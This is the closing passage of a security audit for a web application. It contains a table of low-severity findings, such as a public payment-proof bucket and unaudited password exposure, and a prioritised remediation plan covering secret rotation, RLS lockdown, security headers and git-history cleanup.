| **L‑1** | Duplicate VAPID block | 🔵 Low | 0 | n/a | Hygiene | 1 min |
| **L‑2** | `noindex` on invoices | 🔵 Info | — | Already correct | — | none |
| **L‑3** | `Account.password` exposure (RLS unaudited) | 🔵 Low | TBD | Unknown | Credential leak | 30 min audit |
| **L‑4** | Public payment‑proof bucket | 🔵 Low | 3.0 | Possible | PII (transfer screenshot) | 1 h |
| **L‑5** | Sentry DSN exposure | 🔵 Info | 0 | n/a | None (by design) | none |

---

## Recommended remediation order

1. **Today (≤ 4 h):** rotate every secret in C‑1 → strip them from `.env.example` → strip `VITE_ADMIN_SECRET` and ship the server‑side endpoint from C‑2 → drop `VITE_IPAYMU_*` (H‑1) → audit Supabase redirect allowlist (M‑4).
2. **This week:** lock `guest_access_tokens` RLS via RPC (H‑4) → swap `generateInvoiceCode` to Web Crypto (H‑5) → ship hardened `vercel.json` headers and remove `index.html` meta CSP (H‑2, H‑3, H‑7, M‑6, M‑7).
3. **Next sprint:** scrub git history (C‑1 step 3) → add `npm audit` CI gate → consider SSR cookie‑based auth for H‑6 long‑term mitigation.

---

*End of audit.*
